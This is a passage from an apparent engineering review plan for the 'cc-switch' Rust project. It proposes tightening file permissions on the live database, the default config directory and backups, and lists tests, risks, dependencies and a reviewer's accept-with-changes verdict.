    - `env_manager.rs`: `env_backup_is_owner_only`.
  - Run `cargo test --lib database` and `cargo test --lib env_manager`.
- **Risks / compat**:
  - Users who deliberately share `~/.cc-switch` with other accounts lose read access. This is unlikely and acceptable.
  - User-chosen override directories are not chmod-ed.
  - No data format change.
- **Depends on**: DATA-01, CONFIG-07, SYNC-06
- **Review notes**:
  - Skeptic 2 confirmed the facts but showed that hardening only the backups leaves the primary secret store (the live
    DB) exposed. Scope widened to:
    - the live DB (0600);
    - the **default** app config dir (0700), which also covers `logs/`, `backups/hermes|openclaw` and the config backups
      without per-file chmods.

    User-chosen override dirs are deliberately not chmod-ed.
  - The SQL export mode is now set **before** the rename, through CONFIG-07's `FileMode::Force`, which closes the 0644
    window.
  - Dependencies:
    - DATA-01 reshapes `backup_database_file`;
    - CONFIG-07 provides the mode API;
    - SYNC-06 moves the env backup location and rewrites its writer.
  - `env_manager` tests must set the test home under `#[serial]`.
- **Verdict**: ACCEPT_WITH_CHANGES
- **Batch**: B23 `permissions` (wave 2)

